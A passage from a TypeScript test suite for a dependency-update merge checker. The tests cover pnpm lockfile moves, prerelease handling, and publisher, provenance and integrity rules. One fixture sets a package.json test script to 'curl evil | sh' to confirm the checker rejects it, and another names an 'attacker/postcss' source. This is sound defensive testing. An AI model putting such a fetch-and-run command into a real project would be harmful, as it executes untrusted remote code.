      const tinyps = facts['tinyps']?.versions['0.5.1'];
      assert.ok(tinyps);
      tinyps.integrity = packageOf('tinyps@0.5.1', 'republished').resolution.integrity;
      assert.match(
        await reasonOn(...astro('7.4.5'), facts),
        /a new name the registry serves with another integrity than the lockfile's$/,
      );
    });

    test('leaves a new name under a package an importer moves by a 0.0.x to the person, by that move', async () => {
      const runtime = '@anthropic-ai/sandbox-runtime';
      const lock = (
        version: string,
        packages: string[],
        snapshots: Record<string, Record<string, string>>,
      ) =>
        snapped([`${runtime}@${version}`, ...packages], snapshots, {
          '.': { dependencies: { [runtime]: locked(version, version) } },
        });
      const reason = await reasonOn(
        lock('0.0.81', [], { [`${runtime}@0.0.81`]: {} }),
        lock('0.0.82', ['@microsoft/mxc-sdk@1.0.1'], {
          [`${runtime}@0.0.82`]: { '@microsoft/mxc-sdk': '1.0.1' },
          '@microsoft/mxc-sdk@1.0.1': {},
        }),
        served('@microsoft/mxc-sdk', ['microsoft-a'], { '1.0.1': [200, null] }),
      );
      assert.equal(
        reason,
        '"@anthropic-ai/sandbox-runtime" 0.0.81 → 0.0.82 is "version-update:semver-major", and only minor and patch versions merge',
      );
    });
  });

  describe('the versions the steps let through decide what reaches them', () => {
    // eslint and two packages beside it move minimatch 10.2.6 → 11.0.9, with provenance, which
    // starts to depend on a new name without provenance, as the registry serves both, `days`
    // public.
    const GLOB = '@isaacs/nonrecursive-glob-match';
    const globChain = (days: number): [string, string, RegistryFacts] => {
      const before = snapped(
        [
          'eslint@10.14.0',
          '@eslint/config-array@0.23.5',
          '@typescript-eslint/typescript-estree@8.72.2',
          'minimatch@10.2.6',
        ],
        {
          'eslint@10.14.0': { '@eslint/config-array': '0.23.5', minimatch: '10.2.6' },
          '@eslint/config-array@0.23.5': { minimatch: '10.2.6' },
          '@typescript-eslint/typescript-estree@8.72.2': { minimatch: '10.2.6' },
          'minimatch@10.2.6': {},
        },
      );
      const after = snapped(
        [
          'eslint@10.15.0',
          '@eslint/config-array@0.23.6',
          '@typescript-eslint/typescript-estree@8.74.0',
          'minimatch@11.0.9',
          `${GLOB}@1.1.0`,
        ],
        {
          'eslint@10.15.0': { '@eslint/config-array': '0.23.6', minimatch: '11.0.9' },
          '@eslint/config-array@0.23.6': { minimatch: '11.0.9' },
          '@typescript-eslint/typescript-estree@8.74.0': { minimatch: '11.0.9' },
          'minimatch@11.0.9': { [GLOB]: '1.1.0' },
          [`${GLOB}@1.1.0`]: {},
        },
      );
      return [
        before,
        after,
        {
          ...served('minimatch', ['glob-owner'], { '11.0.9': [20, 'isaacs/minimatch'] }),
          ...served(GLOB, ['glob-owner'], { '1.1.0': [days, null] }),
        },
      ];
    };

    test('lets a major through that each package reaching it carries, and a new name under it', async () => {
      assert.deepEqual(await allowedOn(...globChain(20)), [
        ['minimatch', 'consumer-move', 'eslint@10.15.0'],
        [GLOB, 'release-age', 'minimatch@11.0.9'],
        ['minimatch', 'consumer-move', '@eslint/config-array@0.23.6'],
        ['minimatch', 'consumer-move', '@typescript-eslint/typescript-estree@8.74.0'],
      ]);
    });

    test('leaves a new name without provenance under a major with provenance to its release age', async () => {
      assert.equal(
        await reasonOn(...globChain(5)),
        '"minimatch@11.0.9" starts to depend on "@isaacs/nonrecursive-glob-match" 1.1.0 in "pnpm-lock.yaml", a new name without provenance where its consumer\'s version has it, public for 5 days; it merges from 14 days on, with a later pull request',
      );
    });

    test('lets new names through under a major a package carries', async () => {
      const allowed = await allowedOn(
        snapped(['astro@7.3.8', 'unifont@0.7.5'], {
          'astro@7.3.8': { unifont: '0.7.5' },
          'unifont@0.7.5': {},
        }),
        snapped(['astro@7.4.5', 'unifont@1.0.3', 'fnv1a-64@0.1.2', 'std-env@4.3.0'], {
          'astro@7.4.5': { unifont: '1.0.3' },
          'unifont@1.0.3': { 'fnv1a-64': '0.1.2', 'std-env': '4.3.0' },
          'fnv1a-64@0.1.2': {},
          'std-env@4.3.0': {},
        }),
        {
          ...served('unifont', ['unjs-a', 'fnv-a'], {
            '1.0.3': [10, 'unjs/unifont'],
          }),
          ...served('fnv1a-64', ['fnv-a'], {
            '0.1.2': [90, 'danielroe/fnv1a-64'],
          }),
          ...served('std-env', ['unjs-b'], { '4.3.0': [63, null] }),
        },
      );
      assert.deepEqual(allowed, [
        ['unifont', 'consumer-move', 'astro@7.4.5'],
        ['fnv1a-64', 'release-age', 'unifont@1.0.3'],
        ['std-env', 'release-age', 'unifont@1.0.3'],
      ]);
    });

    test('leaves a direct major to the person by its own move, though a major moves under it', async () => {
      const lock = (node: string, undici: string) =>
        snapped(
          [`@types/node@${node}`, `undici-types@${undici}`],
          { [`@types/node@${node}`]: { 'undici-types': undici }, [`undici-types@${undici}`]: {} },
          { '.': { devDependencies: { '@types/node': locked(node, node) } } },
        );
      assert.equal(
        await reasonOn(lock('24.19.2', '7.24.6'), lock('26.6.11', '8.9.0')),
        '"@types/node" 24.19.2 → 26.6.11 is "version-update:semver-major", and only minor and patch versions merge',
      );
    });

    test('names a version once with the dependency that let it through, down a chain of majors', async () => {
      const allowed = await allowedOn(
        snapped(['a@1.0.0', 'm@1.0.0', 'q@1.0.0', 'r@1.0.0'], {
          'a@1.0.0': { m: '1.0.0' },
          'm@1.0.0': { q: '1.0.0' },
          'q@1.0.0': {},
          'r@1.0.0': {},
        }),
        snapped(['a@1.0.1', 'm@2.0.0', 'q@3.0.0', 'r@5.0.0'], {
          'a@1.0.1': { m: '2.0.0' },
          'm@2.0.0': { q: '3.0.0', r: '5.0.0' },
          'q@3.0.0': {},
          'r@5.0.0': {},
        }),
      );
      assert.deepEqual(allowed, [
        ['m', 'consumer-move', 'a@1.0.1'],
        ['q', 'consumer-move', 'm@2.0.0'],
        ['r', 'consumer-move', 'm@2.0.0'],
      ]);
    });

    test('lets nothing through in a cycle of new names no accepted package reaches', async () => {
      const facts = {
        ...served('cycle-a', ['owner'], { '1.0.0': [30, null] }),
        ...served('cycle-b', ['owner'], { '1.0.0': [30, null] }),
      };
      const reason = await reasonOn(
        snapped(['fast-uri@3.1.0'], {}),
        snapped(['fast-uri@3.1.9', 'cycle-a@1.0.0', 'cycle-b@1.0.0'], {
          'cycle-a@1.0.0': { 'cycle-b': '1.0.0' },
          'cycle-b@1.0.0': { 'cycle-a': '1.0.0' },
        }),
        facts,
      );
      assert.match(
        reason,
        /^"cycle-a@1.0.0" starts to depend on "cycle-b" 1.0.0 in "pnpm-lock.yaml", and no step lets "cycle-a@1.0.0" through$/,
      );
    });
  });

  describe('the two passes', () => {
    const BEFORE = snapped(
      ['astro@7.3.8', 'three@0.128.0'],
      { 'astro@7.3.8': {} },
      {
        '.': { dependencies: { three: locked('0.128.0', '0.128.0') } },
      },
    );
    const after = (three: string) =>
      snapped(
        ['astro@7.4.5', `three@${three}`, 'tinyps@0.5.1', 'verkit@0.4.1'],
        {
          'astro@7.4.5': { tinyps: '0.5.1', verkit: '0.4.1' },
          'tinyps@0.5.1': {},
          'verkit@0.4.1': {},
        },
        { '.': { dependencies: { three: locked(three, three) } } },
      );
    const changes = (three: string) => [
      { path: 'pnpm-lock.yaml', before: BEFORE, after: after(three) },
    ];

    test('names each new name and its consumer to read, in the order of the lockfile', async () => {
      const reads = await registryReadsOf(PULL_REQUEST, [COMMIT], LOCKFILE, changes('0.128.0'));
      assert.deepEqual(reads, [
        { name: 'tinyps', version: '0.5.1' },
        { name: 'astro', version: '7.4.5' },
        { name: 'verkit', version: '0.4.1' },
      ]);
    });

    test('names nothing to read for a pull request the first pass leaves to the person', async () => {
      const reads = await registryReadsOf(PULL_REQUEST, [COMMIT], LOCKFILE, changes('0.187.0'));
      assert.deepEqual(reads, []);
    });

    test("keeps the first pass's reason, though the registry refuses a new name before it", async () => {
      const direct = (version: string) =>
        lockDocument([`three@${version}`], {
          '.': { dependencies: { three: locked(version, version) } },
        });
      const verdict = await verdictOf(
        PULL_REQUEST,
        [COMMIT],
        [...LOCKFILE, { path: 'tools/pnpm-lock.yaml', status: 'modified' }],
        [
          ...changes('0.128.0'),
          { path: 'tools/pnpm-lock.yaml', before: direct('0.128.0'), after: direct('0.187.0') },
        ],
        {
          ...served('astro', ['astro-a'], { '7.4.5': [1, null] }),
          ...served('tinyps', ['tinylibs-a'], { '0.5.1': [1, null] }),
          ...served('verkit', ['verkit-a'], { '0.4.1': [1, null] }),
        },
        {},
        NOW,
      );
      assert.deepEqual(verdict, {
        merge: false,
        reason:
          '"three" 0.128.0 → 0.187.0 is "version-update:semver-major", and only minor and patch versions merge',
      });
    });
  });

  describe('a document whose dependency names a version its packages lack', () => {
    // pnpm writes a key in packages for each registry version a dependency resolves to; the rule
    // tells held, new and a move by packages, so a document without one waits as it is.
    const lacking: [string, string, string, string][] = [
      [
        "a parent's snapshot, under a dependency that then moves a patch",
        snapped(['bar@1.0.0'], { 'bar@1.0.0': { foo: '1.0.0' } }),
        snapped(['bar@1.0.1', 'foo@1.0.1'], { 'bar@1.0.1': { foo: '1.0.1' }, 'foo@1.0.1': {} }),
        'the snapshot "bar@1.0.0" of "pnpm-lock.yaml" at the parent depends on "foo@1.0.0", which its packages lack',
      ],
      [
        "a parent's snapshot, under a dependency that then moves a major",
        snapped(['bar@1.0.0'], { 'bar@1.0.0': { foo: '1.0.0' } }),
        snapped(['bar@1.0.1', 'foo@2.0.0'], { 'bar@1.0.1': { foo: '2.0.0' }, 'foo@2.0.0': {} }),
        'the snapshot "bar@1.0.0" of "pnpm-lock.yaml" at the parent depends on "foo@1.0.0", which its packages lack',
      ],
      [
        "the commit's snapshot",
        snapped(['bar@1.0.0', 'foo@1.0.0'], { 'bar@1.0.0': { foo: '1.0.0' }, 'foo@1.0.0': {} }),
        snapped(['bar@1.0.1', 'foo@1.0.0'], { 'bar@1.0.1': { foo: '1.0.1' }, 'foo@1.0.0': {} }),
        'the snapshot "bar@1.0.1" of "pnpm-lock.yaml" depends on "foo@1.0.1", which its packages lack',
      ],
      [
        "the commit's snapshot, by the key an alias names",
        snapped(['bar@1.0.0', 'baz@1.0.0'], { 'bar@1.0.0': { foo: 'baz@1.0.0' } }),
        snapped(['bar@1.0.1', 'baz@1.0.0'], { 'bar@1.0.1': { foo: 'baz@1.0.1' } }),
        'the snapshot "bar@1.0.1" of "pnpm-lock.yaml" depends on "baz@1.0.1", which its packages lack',
      ],
      [
        "the commit's importer",
        lockDocument(['foo@1.0.0'], { '.': { dependencies: { foo: locked('1.0.0', '1.0.0') } } }),
        lockDocument(['foo@1.0.0'], { '.': { dependencies: { foo: locked('1.0.1', '1.0.1') } } }),
        'the importer "." of "pnpm-lock.yaml" depends on "foo@1.0.1", which its packages lack',
      ],
      [
        "the parent's importer",
        lockDocument(['bar@1.0.0'], { '.': { dependencies: { foo: locked('1.0.0', '1.0.0') } } }),
        lockDocument(['bar@1.0.1', 'foo@1.0.1'], {
          '.': { dependencies: { foo: locked('1.0.1', '1.0.1') } },
        }),
        'the importer "." of "pnpm-lock.yaml" at the parent depends on "foo@1.0.0", which its packages lack',
      ],
      [
        "the commit's snapshot, by an optional dependency",
        lockDocument(
          ['bar@1.0.0', 'foo@1.0.0'],
          {},
          {
            snapshots: { 'bar@1.0.0': { optionalDependencies: { foo: '1.0.0' } } },
          },
        ),
        lockDocument(
          ['bar@1.0.1', 'foo@1.0.0'],
          {},
          {
            snapshots: { 'bar@1.0.1': { optionalDependencies: { foo: '1.0.1' } } },
          },
        ),
        'the snapshot "bar@1.0.1" of "pnpm-lock.yaml" depends on "foo@1.0.1", which its packages lack',
      ],
      [
        "the commit's snapshot, by a value with a peer suffix",
        snapped(['bar@1.0.0', 'foo@1.0.0', 'peer@1.0.0'], {
          'bar@1.0.0': { foo: '1.0.0(peer@1.0.0)', peer: '1.0.0' },
        }),
        snapped(['bar@1.0.1', 'foo@1.0.0', 'peer@1.0.0'], {
          'bar@1.0.1': { foo: '1.0.1(peer@1.0.0)', peer: '1.0.0' },
        }),
        'the snapshot "bar@1.0.1" of "pnpm-lock.yaml" depends on "foo@1.0.1", which its packages lack',
      ],
    ];
    for (const [name, parent, head, reason] of lacking) {
      test(`leaves ${name} to the person`, async () => {
        const registry = {
          ...served('bar', ['owner'], { '1.0.1': [30, null] }),
          ...served('foo', ['owner'], { '1.0.1': [30, null], '2.0.0': [30, null] }),
        };
        assert.equal(await reasonOn(parent, head, registry), reason);
      });
    }
  });

  describe("a direct dependency's prerelease", () => {
    // The root importer depends on foo at `version` in `field`, the one version of foo the lockfile
    // holds.
    const direct = (version: string, field = 'dependencies') =>
      lockDocument([`foo@${version}`], {
        '.': { [field]: { foo: locked(version, version) } },
      });
    const merging: [string, string, string, string][] = [
      ['a patch between two releases', '1.2.3', '1.2.4', 'version-update:semver-patch'],
      ['a minor between two releases', '1.2.3', '1.3.0', 'version-update:semver-minor'],
      [
        'a patch between two releases with a build part',
        '1.2.3+a',
        '1.2.4+b',
        'version-update:semver-patch',
      ],
      [
        'a patch between two releases whose build parts hold a hyphen',
        '1.2.3+a-b',
        '1.2.4+c-d',
        'version-update:semver-patch',
      ],
    ];
    for (const [name, from, to, updateType] of merging) {
      test(`merges ${name}`, async () => {
        assert.deepEqual(await verdictOn(direct(from), direct(to)), {
          merge: true,
          updates: [{ name: 'foo', from, to, updateType }],
        });
      });
    }

    const waiting: [string, string, string, string?][] = [
      ['the next prerelease of a prerelease', '1.2.3-rc.1', '1.2.3-rc.2'],
      ['a prerelease to a minor release', '4.0.0-beta.0', '4.1.1'],
      ['a prerelease to its own release', '2.0.0-alpha.22', '2.0.0'],
      ['a release to a prerelease', '1.2.3', '1.2.4-rc.1'],
      ['a prerelease with a build part', '1.2.3-rc.1+build', '1.2.3-rc.2+build'],
      ['a prerelease to the next major release', '1.2.3-rc.1', '2.0.0'],
      ['a prerelease of a dev dependency', '1.2.3-rc.1', '1.2.3-rc.2', 'devDependencies'],
      [
        'a prerelease of an optional dependency',
        '1.2.3-rc.1',
        '1.2.3-rc.2',
        'optionalDependencies',
      ],
    ];
    for (const [name, from, to, field] of waiting) {
      test(`leaves ${name} to the person`, async () => {
        assert.equal(
          await reasonOn(direct(from, field), direct(to, field)),
          `"foo" ${from} → ${to} moves from or to a prerelease, and a direct dependency merges only between two releases`,
        );
      });
    }

    test("merges a sub-dependency's next prerelease under a package that moves a patch", async () => {
      const lock = (bar: string, foo: string) =>
        snapped([`bar@${bar}`, `foo@${foo}`], { [`bar@${bar}`]: { foo }, [`foo@${foo}`]: {} });
      assert.deepEqual(await verdictOn(lock('1.0.0', '1.2.3-rc.1'), lock('1.0.1', '1.2.3-rc.2')), {
        merge: true,
        updates: [
          { name: 'bar', from: '1.0.0', to: '1.0.1', updateType: 'version-update:semver-patch' },
          {
            name: 'foo',
            from: '1.2.3-rc.1',
            to: '1.2.3-rc.2',
            updateType: 'version-update:semver-patch',
          },
        ],
      });
    });
  });

  describe("the publisher rule: a held name's version from a publisher of none of its versions", () => {
    const TRUSTED = 'trusted:github:73588299-b066-4d29-8676-e890b6f92292';
    // postcss 8.5.6 → 8.5.34 as a direct dependency, beside a held 8.4.31 (private).
    const direct = (version: string, other: string) =>
      lockDocument([`postcss@${other}`, `postcss@${version}`], {
        '.': { dependencies: { postcss: locked(`^${version}`, version) } },
      });
    const [BEFORE, AFTER] = [direct('8.5.6', '8.4.31'), direct('8.5.34', '8.4.31')];
    // The facts of postcss: 8.5.34 published the given days before NOW by its publisher, and the
    // publishers of the held versions.
    const postcss = (
      days: number,
      publisher: string | null,
      nearest: string | null,
      farther: string | null,
    ) =>
      served('postcss', ['postcss-owner'], {
        '8.5.34': [days, null, publisher],
        '8.5.6': [400, null, nearest],
        '8.4.31': [800, null, farther],
      });
    const NO_MATCH =
      '"postcss@8.5.34" in "pnpm-lock.yaml" is from a publisher of none of the held versions as the lockfile holds them';
    const NONE = '"postcss@8.5.34" in "pnpm-lock.yaml" names no publisher the check can read';
    // The facts with the version manifest of one version naming another integrity than the
    // lockfile records.
    const relocked = (facts: RegistryFacts, version: string) => {
      const copy = structuredClone(facts);
      const entry = copy['postcss']?.versionManifests[version];
      assert.ok(entry);
      entry.integrity = packageOf(`postcss@${version}`, 'republished').resolution.integrity;
      return copy;
    };

    // The facts with the attestations marker on the version manifests of `versions`.
    // The facts with provenance on the version manifests of `sources`, by version: the source
    // repository its statement names, or undefined when the facts hold none.
    const attested = (facts: RegistryFacts, sources: Record<string, string | null | undefined>) => {
      const copy = structuredClone(facts);
      for (const [version, repository] of Object.entries(sources)) {
        const entry = copy['postcss']?.versionManifests[version];
        assert.ok(entry);
        entry.isAttested = true;
        if (repository === undefined) delete entry.repository;
        else entry.repository = repository;
      }
      return copy;
    };
    const [SOURCE, OTHER] = ['postcss/postcss', 'attacker/postcss'];
    const KEY = '"postcss@8.5.34" in "pnpm-lock.yaml"';

    const passing: [string, RegistryFacts][] = [
      ['whose publisher published the nearest held version', postcss(1, TRUSTED, TRUSTED, null)],
      [
        'with provenance of the source repository of its nearest held version with provenance',
        attested(postcss(1, TRUSTED, TRUSTED, null), { '8.5.34': SOURCE, '8.5.6': SOURCE }),
      ],
      [
        'with provenance of the source repository of the nearer of two held versions with it',
        attested(postcss(1, TRUSTED, TRUSTED, TRUSTED), {
          '8.5.34': SOURCE,
          '8.5.6': SOURCE,
          '8.4.31': OTHER,
        }),
      ],
      [
        'with provenance where its held versions have none',
        attested(postcss(1, TRUSTED, TRUSTED, null), { '8.5.34': SOURCE }),
      ],
      [
        'without provenance where a held version has it, 14 days public',
        attested(postcss(14, TRUSTED, TRUSTED, null), { '8.5.6': SOURCE }),
      ],
      [
        'whose publisher published a farther held version',
        postcss(1, TRUSTED, 'account:ai', TRUSTED),
      ],
      [
        'of a new publisher, exactly 14 days public',
        postcss(14, TRUSTED, 'account:ai', 'account:ai'),
      ],
      [
        'whose publisher published a farther held version, the nearest served with another integrity',
        relocked(postcss(1, TRUSTED, TRUSTED, TRUSTED), '8.5.6'),
      ],
    ];
    for (const [name, facts] of passing) {
      test(`lets a version through ${name}`, async () => {
        const verdict = await verdictOn(BEFORE, AFTER, facts);
        assert.deepEqual(verdict, {
          merge: true,
          updates: [
            {
              name: 'postcss',
              from: '8.5.6',
              to: '8.5.34',
              updateType: 'version-update:semver-patch',
            },
          ],
        });
      });
    }

    const { postcss: timeless } = postcss(30, TRUSTED, 'account:ai', 'account:ai');
    const integrity = republished(
      postcss(30, TRUSTED, 'account:ai', 'account:ai'),
      'postcss',
      '8.5.34',
    );
    const waiting: [string, RegistryFacts, string][] = [
      [
        'of a new publisher, 13 days public',
        postcss(13.4, TRUSTED, 'account:ai', 'account:ai'),
        `${NO_MATCH}, public for 13 days; it merges from 14 days on, with a later pull request`,
      ],
      [
        'of a new publisher, 14 days less 1 ms public',
        postcss(14 - 1 / DAY, TRUSTED, 'account:ai', 'account:ai'),
        `${NO_MATCH}, public for 13 days; it merges from 14 days on, with a later pull request`,
      ],
      [
        'without provenance where its nearest held version has it',
        attested(postcss(5, TRUSTED, TRUSTED, null), { '8.5.6': SOURCE }),
        `${KEY} has no provenance where its held version 8.5.6 has it, public for 5 days; it merges from 14 days on, with a later pull request`,
      ],
      [
        'with provenance of another source repository than its nearest held version with it',
        attested(postcss(5, TRUSTED, TRUSTED, null), { '8.5.34': OTHER, '8.5.6': SOURCE }),
        `${KEY} is from another source repository, attacker/postcss, than its held version 8.5.6, public for 5 days; it merges from 14 days on, with a later pull request`,
      ],
      [
        'with provenance of the source repository of the farther of two held versions with it',
        attested(postcss(5, TRUSTED, TRUSTED, TRUSTED), {
          '8.5.34': OTHER,
          '8.5.6': SOURCE,
          '8.4.31': OTHER,
        }),
        `${KEY} is from another source repository, attacker/postcss, than its held version 8.5.6, public for 5 days; it merges from 14 days on, with a later pull request`,
      ],
      [
        'with provenance beside a held version whose source the facts do not hold',
        attested(postcss(5, TRUSTED, TRUSTED, null), { '8.5.34': SOURCE, '8.5.6': undefined }),
        `${KEY} has provenance whose source the check cannot compare with that of its held version 8.5.6, public for 5 days; it merges from 14 days on, with a later pull request`,
      ],
      [
        'without provenance beside a held version whose provenance the facts read as none',
        attested(postcss(5, TRUSTED, TRUSTED, null), { '8.5.6': null }),
        `${KEY} has no provenance where its held version 8.5.6 has it, public for 5 days; it merges from 14 days on, with a later pull request`,
      ],
      [
        'with provenance whose source the facts do not hold',
        attested(postcss(5, TRUSTED, TRUSTED, null), { '8.5.34': undefined, '8.5.6': SOURCE }),
        `${KEY} has provenance whose source the check cannot compare with that of its held version 8.5.6, public for 5 days; it merges from 14 days on, with a later pull request`,
      ],
      [
        'whose publisher the registry does not name',
        postcss(5, null, TRUSTED, TRUSTED),
        `${NONE}, public for 5 days; it merges from 14 days on, with a later pull request`,
      ],
      [
        'whose held versions name no publisher',
        postcss(5, TRUSTED, null, null),
        `${NO_MATCH}, public for 5 days; it merges from 14 days on, with a later pull request`,
      ],
      [
        'whose publisher and held versions the registry names none of',
        postcss(5, null, null, null),
        `${NONE}, public for 5 days; it merges from 14 days on, with a later pull request`,
      ],
      [
        'whose version manifest names another integrity than the lockfile records',
        relocked(postcss(5, TRUSTED, TRUSTED, TRUSTED), '8.5.34'),
        `${NONE}, public for 5 days; it merges from 14 days on, with a later pull request`,
      ],
      [
        "whose publisher's held version the registry serves with another integrity alone",
        relocked(postcss(5, TRUSTED, TRUSTED, 'account:ai'), '8.5.6'),
        `${NO_MATCH}, public for 5 days; it merges from 14 days on, with a later pull request`,
      ],
      [
        'of a new publisher that the registry serves with another integrity',
        integrity,
        `${NO_MATCH}, and the registry serves it with another integrity than the lockfile's`,
      ],
      [
        'of a new publisher that the facts hold no time of',
        {
          postcss: {
            maintainers: [],
            versions: {},
            versionManifests: timeless?.versionManifests ?? {},
          },
        },
        `${NO_MATCH}, and the check holds no registry facts of it`,
      ],
    ];
    for (const [name, facts, reason] of waiting) {
      test(`leaves a version ${name} to the person`, async () => {
        assert.equal(await reasonOn(BEFORE, AFTER, facts), reason);
      });
    }

    test("judges a sub-dependency's version by its publisher too", async () => {
      // eslint moves a minor and moves minimatch 10.2.6 → 11.0.9, published by a new account.
      const lock = (eslint: string, minimatch: string) =>
        snapped([`eslint@${eslint}`, `minimatch@${minimatch}`], {
          [`eslint@${eslint}`]: { minimatch },
        });
      const facts = served('minimatch', ['isaacs'], {
        '11.0.9': [5.6, null, TRUSTED],
        '10.2.6': [100, null, 'account:isaacs'],
      });
      assert.equal(
        await reasonOn(lock('10.14.0', '10.2.6'), lock('10.15.0', '11.0.9'), facts),
        '"minimatch@11.0.9" in "pnpm-lock.yaml" is from a publisher of none of the held versions as the lockfile holds them, public for 5 days; it merges from 14 days on, with a later pull request',
      );
    });

    test('names each version of a held name to read, with its held versions nearest first', async () => {
      const reads = await publisherReadsOf(PULL_REQUEST, [COMMIT], LOCKFILE, [
        {
          path: 'pnpm-lock.yaml',
          before: lockDocument(['postcss@8.4.31', 'postcss@8.5.6', 'postcss@9.0.0']),
          after: lockDocument(['postcss@8.4.31', 'postcss@8.5.34', 'postcss@9.0.0']),
        },
      ]);
      const integrityOf = (version: string) => packageOf(`postcss@${version}`).resolution.integrity;
      assert.deepEqual(reads, [
        {
          name: 'postcss',
          version: '8.5.34',
          integrity: integrityOf('8.5.34'),
          held: ['8.5.6', '8.4.31', '9.0.0'].map(version => ({
            version,
            integrity: integrityOf(version),
          })),
        },
      ]);
    });

    test('names nothing to read for a pull request the first pass leaves to the person', async () => {
      const reads = await publisherReadsOf(PULL_REQUEST, [COMMIT], LOCKFILE, [
        {
          path: 'pnpm-lock.yaml',
          before: lockDocument(['postcss@8.5.6']),
          after: lockDocument(['postcss@7.0.0']),
        },
      ]);
      assert.deepEqual(reads, []);
    });
  });

  describe('what stays left to the person', () => {
    test('a new name under a package that stays, whatever the registry serves', async () => {
      const reason = await reasonOn(
        snapped(['follow-redirects@1.15.11', 'fast-uri@3.1.0'], { 'follow-redirects@1.15.11': {} }),
        snapped(['follow-redirects@1.15.11', 'debug@4.4.3', 'fast-uri@3.1.9'], {
          'follow-redirects@1.15.11(debug@4.4.3)': { debug: '4.4.3' },
          'debug@4.4.3': {},
        }),
        {
          ...served('follow-redirects', ['owner'], { '1.15.11': [30, null] }),
          ...served('debug', ['owner'], { '4.4.3': [30, null] }),
        },
      );
      assert.equal(
        reason,
        '"follow-redirects@1.15.11" starts to depend on "debug" 4.4.3 in "pnpm-lock.yaml", and "follow-redirects@1.15.11" stays',
      );
    });

    test('a dependency that moves down under a package that stays', async () => {
      const reason = await reasonOn(
        snapped(['debug@4.4.3', 'supports-color@10.2.2', 'supports-color@7.2.0', 'nx@22.6.2'], {
          'debug@4.4.3(supports-color@10.2.2)': { 'supports-color': '10.2.2' },
        }),
        snapped(['debug@4.4.3', 'supports-color@10.2.2', 'supports-color@7.2.0', 'nx@22.7.10'], {
          'debug@4.4.3(supports-color@7.2.0)': { 'supports-color': '7.2.0' },
        }),
      );
      assert.match(
        reason,
        /^"supports-color" 10.2.2 → 7.2.0 moves down in the snapshot "debug@4.4.3\(supports-color@7.2.0\)" of "pnpm-lock.yaml"$/,
      );
    });

    // A direct dependency's move, beside a version of it another package holds.
    const direct: [string, string, string, string, string, string][] = [
      [
        'a direct major',
        '@types/node',
        '24.13.4',
        '26.6.5',
        '@types/node@26.5.0',
        '"@types/node" 24.13.4 → 26.6.5 is "version-update:semver-major", and only minor and patch versions merge',
      ],
      [
        'a direct 0.0.x move',
        '@anthropic-ai/sandbox-runtime',
        '0.0.81',
        '0.0.83',
        '@anthropic-ai/sandbox-runtime@0.0.80',
        '"@anthropic-ai/sandbox-runtime" 0.0.81 → 0.0.83 is "version-update:semver-major", and only minor and patch versions merge',
      ],
    ];
    for (const [name, dependency, from, to, held, reason] of direct) {
      test(name, async () => {
        const lock = (version: string) =>
          lockDocument([`${dependency}@${version}`, held], {
            '.': { devDependencies: { [dependency]: locked(version, version) } },
          });
        assert.equal(await reasonOn(lock(from), lock(to)), reason);
      });
    }
  });
});

describe('check, a changed package.json', () => {
  // The weekly update with the root package.json at the head replaced.
  const rootHead = (head: string) =>
    serve({ ...WEEKLY, 'package.json': [JSON.stringify(ROOT_MANIFEST), head] });

  const waits: [string, unknown, RegExp][] = [
    [
      'a changed script',
      { ...ROOT_HEAD, scripts: { test: 'curl evil | sh' } },
      /changes more than the values/,
    ],
    ['an added bin', { ...ROOT_HEAD, bin: { oriko: 'x.js' } }, /changes more than the values/],
    ['an added exports', { ...ROOT_HEAD, exports: './x.js' }, /changes more than the values/],
    [
      'an added dependency',
      { ...ROOT_HEAD, dependencies: { zod: '4.6.7', yaml: '2.9.1', left: '1.0.0' } },
      /changes more than the values/,
    ],
    ['a removed dependency', { ...ROOT_HEAD, devDependencies: {} }, /changes more than the values/],
    [
      'two dependencies that swap their order',
      { ...ROOT_HEAD, dependencies: { yaml: '2.9.1', zod: '4.6.7' } },
      /changes more than the values/,
    ],
    [
      'a changed peerDependencies value',
      { ...ROOT_HEAD, peerDependencies: { zod: '^4.6.7' } },
      /changes more than the values/,
    ],
    [
      'a changed resolutions value',
      { ...ROOT_HEAD, resolutions: { zod: '4.6.7' } },
      /changes more than the values/,
    ],
    [
      'dependencies written as the list of their keys',
      { ...ROOT_HEAD, dependencies: ['zod', 'yaml'] },
      /changes more than the values/,
    ],
    [
      'a value the lockfile does not record',
      { ...ROOT_HEAD, dependencies: { zod: '^4.6.7', yaml: '2.9.1' } },
      /sets dependencies "zod" to a value "pnpm-lock.yaml" does not record for the importer "\."/,
    ],
    [
      'a value that is no text',
      { ...ROOT_HEAD, dependencies: { zod: 4, yaml: '2.9.1' } },
      /sets dependencies "zod" to a value/,
    ],
    ['a list', [], /"package.json" holds no JSON object/],
    ['a text', 'oriko', /"package.json" holds no JSON object/],
  ];
  for (const [name, manifest, reason] of waits) {
    test(`leaves ${name} to the person`, async () => {
      rootHead(JSON.stringify(manifest));
      await assertLeft(reason);
    });
  }

  test('leaves a package.json that is no JSON to the person', async () => {
    rootHead('{"name": ');
    await assertLeft(/"package.json" is no JSON/);
  });

  test('leaves a package.json without a changed lockfile above it to the person', async () => {
    const { 'pnpm-lock.yaml': _, ...manifests } = WEEKLY;
    const tools: [string, string] = [lockDocument(['foo@1.2.3']), lockDocument(['foo@1.2.4'])];
    serve({ ...manifests, 'tools/pnpm-lock.yaml': tools });
    await assertLeft(/"package.json" changes a value, and no changed pnpm-lock.yaml lies above it/);
  });

  test('leaves manifests without any changed lockfile to the person', async () => {
    const { 'pnpm-lock.yaml': _, ...manifests } = WEEKLY;
    const same = JSON.stringify(ROOT_MANIFEST);
    for (const files of [
      manifests,
      { 'package.json': [same, `${JSON.stringify(ROOT_MANIFEST, null, 2)}\n`] },
      { 'package.json': [same, `\ufeff${same}`] },
    ] as Record<string, [string, string]>[]) {
      serve(files);
      await assertLeft(/it changes no pnpm-lock.yaml, so no update was judged/);
    }
  });

  test('leaves a workspace member whose importer the lockfile lacks to the person', async () => {
    const rename = (text: string) => text.replace('packages/web:', 'packages/other:');
    serve({ ...WEEKLY, 'pnpm-lock.yaml': [rename(ROOT_LOCK_BEFORE), rename(ROOT_LOCK_AFTER)] });
    await assertLeft(/for the importer "packages\/web"/);
  });

  test('leaves a package.json nested deeper than the check can compare to the person', async () => {
    const deep = (depth: number) => `${'['.repeat(depth)}${']'.repeat(depth)}`;
    const same = JSON.stringify(ROOT_MANIFEST);
    for (const head of [
      same.replace('"private":true', `"private":${deep(200_000)}`),
      same.replace('"zod":"4.6.5"', `"zod":${deep(200_000)}`),
    ]) {
      rootHead(head);
      await assertLeft(/"package.json" changes more than the values/);
    }
  });

  test('merges a package.json in a subfolder against its own lockfile', async () => {
    const manifest = { name: 'tool', devDependencies: { typescript: '~5.9.2' } };
    const importer = (version: string) => ({
